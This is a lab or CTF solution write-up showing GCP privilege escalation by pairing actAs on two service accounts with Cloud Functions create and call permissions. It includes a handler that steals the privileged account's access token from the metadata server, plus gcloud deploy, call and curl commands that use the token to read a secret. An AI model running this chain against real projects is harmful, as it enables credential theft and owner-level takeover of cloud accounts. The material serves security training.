# Solution: Gen1 Cloud Function Creation with actAs to Admin

If you've spent time around AWS privilege escalation, this attack will feel immediately familiar: it's `iam:PassRole` + `lambda:CreateFunction`, just wearing a GCP costume. GCP's equivalent of PassRole is `iam.serviceAccounts.actAs` -- the permission that lets a principal attach a service account's identity to a new piece of compute. On its own, `actAs` looks harmless; it's the permission you're *supposed* to grant to automation identities so they can run workloads under a dedicated service account instead of their own. The danger only appears when you combine it with the ability to create that compute yourself. At that point, whoever holds both permissions can run arbitrary code as whatever identity they choose to attach -- and any code running inside that compute can reach the local metadata server and simply ask for that identity's OAuth access token.

This lab walks through that combination using a **1st-generation** Cloud Function. The gen1 path differs from its gen2 sibling (`gcp-cloudrunservicefunctions-001`) in two ways that are worth understanding before you start, because they change which permissions you need:

1. **How you invoke it.** A gen1 function is invoked through the Cloud Functions `CallFunction` API — `cloudfunctions.functions.call` — not through Cloud Run. There's no OIDC identity token to mint and no `run.routes.invoke`. You call the function by name, and whatever the handler returns comes straight back to you in the response's `result` field. That is where your stolen token will be.
2. **Who builds it.** Deploying a gen1 function kicks off a Cloud Build job to compile your source, and the API re-checks `iam.serviceAccounts.actAs` on **both** the runtime service account (`serviceAccountEmail`) *and* the build service account (`buildServiceAccount`). This lab models that realistically with two separate accounts: `pl-prod-cfv1001-target` is the privileged runtime identity (whose token you steal), and `pl-prod-cfv1001-build` is a separate, non-privileged account holding only the minimal Cloud Build permissions. So you need `actAs` on **both** — two distinct grants. (Omit `buildServiceAccount` and the build falls back to the Compute Engine default SA, which you'd then need `actAs` on instead.)

## The Challenge

You start as `pl-prod-cfv1001-start`, a service account with no project-level IAM roles of its own. It can't list Compute Engine instances, can't read Cloud Storage objects, and definitely can't read Secret Manager secrets.

What it *does* have is a set of narrowly-scoped custom-role grants: `iam.serviceAccounts.actAs` on **two** service accounts -- the privileged `pl-prod-cfv1001-target` (the runtime identity) and the minimal `pl-prod-cfv1001-build` (the Cloud Build build identity) -- plus `cloudfunctions.functions.create`, `cloudfunctions.functions.sourceCodeSet`, `cloudfunctions.operations.get`, and `cloudfunctions.functions.call` at the project level. Individually, each of those grants looks like a reasonable automation permission -- deploy functions, attach a service identity to them, invoke them. Together, they're a complete privilege escalation primitive.

The target service account, `pl-prod-cfv1001-target`, holds `roles/owner` on the project -- GCP's most powerful primitive role. Your job is to find a way to run code as that account.

## Reconnaissance

Confirm your starting identity and its blind spots:

```bash
gcloud auth list --filter=status:ACTIVE --format='value(account)'
# pl-prod-cfv1001-start@<project_id>.iam.gserviceaccount.com

gcloud secrets versions access latest --secret=pl-cfv1001-flag
# ERROR: (gcloud.secrets.versions.access) PERMISSION_DENIED: Permission
# 'secretmanager.versions.access' denied on resource ...
```

No direct access, as expected. Next, look at what other service accounts exist and what they can do:

```bash
gcloud iam service-accounts list --format='value(email)'

gcloud projects get-iam-policy <project_id> \
  --flatten="bindings[].members" \
  --filter="bindings.members:pl-prod-cfv1001-target@<project_id>.iam.gserviceaccount.com" \
  --format="table(bindings.role)"
# roles/owner
```

`roles/owner` on `pl-prod-cfv1001-target`. That's the prize. Now check what your own identity is allowed to do with it:

```bash
gcloud iam service-accounts get-iam-policy \
  pl-prod-cfv1001-target@<project_id>.iam.gserviceaccount.com
```

The policy includes a binding granting a custom role -- scoped to exactly `iam.serviceAccounts.actAs` -- to your starting service account. That single grant means you're allowed to attach this account's identity to new compute you create. And a quick look at your own IAM policy bindings confirms you also hold `cloudfunctions.functions.create`, `.sourceCodeSet`, `.operations.get`, and `.call` at the project level. Those two grants, taken together, are the entire vulnerability.

## Exploitation

`actAs` on `pl-prod-cfv1001-target` lets you attach it as the function's runtime identity, and `actAs` on `pl-prod-cfv1001-build` lets you attach that minimal account as the Cloud Build build identity. `cloudfunctions.functions.create` and `.sourceCodeSet` let you build and deploy the function. And `cloudfunctions.functions.call` lets you invoke it directly, with your own starting identity, no public HTTP trigger or `setIamPolicy` change required.

Start by writing a minimal gen1 HTTP handler that does one thing: read the OAuth access token attached to the compute it's running on, from the local metadata server that every GCP workload exposes. A gen1 Python function takes a Flask request and returns a response -- no `functions_framework` decorator needed.

```python
# main.py
import json
import urllib.request

METADATA_URL = (
    "http://metadata.google.internal/computeMetadata/v1/"
    "instance/service-accounts/default/token"
)

def exfiltrate_token(request):
    req = urllib.request.Request(METADATA_URL, headers={"Metadata-Flavor": "Google"})
    with urllib.request.urlopen(req, timeout=5) as resp:
        return (resp.read(), 200, {"Content-Type": "application/json"})
```

Deploy it as a 1st-generation Cloud Function, attaching the **target** SA as the runtime identity and the **build** SA as the Cloud Build build identity:

```bash
gcloud functions deploy pl-cfv1001-exfil \
  --no-gen2 \
  --runtime=python312 \
  --region=<region> \
  --source=. \
  --entry-point=exfiltrate_token \
  --trigger-http \
  --no-allow-unauthenticated \
  --service-account=pl-prod-cfv1001-target@<project_id>.iam.gserviceaccount.com \
  --build-service-account=projects/<project_id>/serviceAccounts/pl-prod-cfv1001-build@<project_id>.iam.gserviceaccount.com
```

The `--build-service-account` flag is the gen1-specific move: a gen1 deploy re-checks `actAs` on the build identity, so you need `actAs` on the build SA as well as the runtime SA. Here they're two different accounts (realistic — nobody gives the `roles/owner` account build duties), so this is genuinely two `actAs` grants. If you omitted `--build-service-account`, the build would fall back to the Compute Engine default SA and you'd need `actAs` on *that* instead.

Once the function reports `ACTIVE`, invoke it through the `CallFunction` API:

```bash
gcloud functions call pl-cfv1001-exfil --no-gen2 --region=<region> --data='{}'
```

You did not need to make the function public. `cloudfunctions.functions.call` authorizes your starting identity to invoke it directly, and the function executes as the target service account regardless of who called it. The handler's return value -- the token JSON -- comes back in the `result` field.

## Verification

The `result` field is a JSON payload containing an `access_token` field -- a short-lived OAuth 2.0 bearer token, minted for `pl-prod-cfv1001-target`. Save it and confirm the identity switch by attempting something your starting account couldn't do directly:

```bash
EXFILTRATED_TOKEN=$(gcloud functions call pl-cfv1001-exfil --no-gen2 --region=<region> --data='{}' \
  --format='value(result)' | jq -r '.access_token')

curl -H "Authorization: Bearer $EXFILTRATED_TOKEN" \
  "https://cloudresourcemanager.googleapis.com/v1/projects/<project_id>"
```

Where your own credentials would have been denied, the request authorized with the exfiltrated token succeeds -- direct evidence that you're now operating with the target service account's `roles/owner` project permissions.

## Capture the Flag

The CTF flag lives as the latest version of a Secret Manager secret. The target service account holds `roles/owner`, which natively includes `secretmanager.versions.access`. Use the exfiltrated bearer token directly against the REST API:

```bash
curl -H "Authorization: Bearer $EXFILTRATED_TOKEN" \
  "https://secretmanager.googleapis.com/v1/projects/<project_id>/secrets/pl-cfv1001-flag/versions/latest:access"
```

This works because `roles/owner` includes `secretmanager.versions.access`, so controlling the target service account is sufficient to read the flag -- no extra grant is needed. The exfiltrated token authenticates as that account, so it carries all of its project-wide `roles/owner` permissions. Note that you never had `iam.serviceAccounts.actAs` in a form that lets you run `gcloud ... --impersonate-service-account` interactively for arbitrary commands -- you only had the ability to attach the identity to compute you controlled. The raw bearer token you exfiltrated from that compute is what does the work here.

## What Happened

You escalated from a service account with zero project-level permissions to one holding `roles/owner` -- and from there to a project secret -- by combining grants that look individually reasonable: `actAs` on two service accounts (a runtime identity and a build identity), and the ability to create and call a Cloud Function. Neither permission alone would have gotten you anywhere. Together, they let you build a purpose-built credential thief, deploy it so it runs as the privileged target, and invoke it with your own identity.

This pattern generalizes far beyond Cloud Functions. Any GCP compute service that accepts a `--service-account` (or equivalent) flag at creation time -- Compute Engine instances, Cloud Run services, GKE workloads, Cloud Build triggers -- creates the same escalation primitive when paired with `actAs` on a privileged account. The gen1 wrinkle worth remembering is the second attachment point: the *build* service account is just as much an `actAs` sink as the runtime service account, and a security model that only watches the runtime identity will miss it.
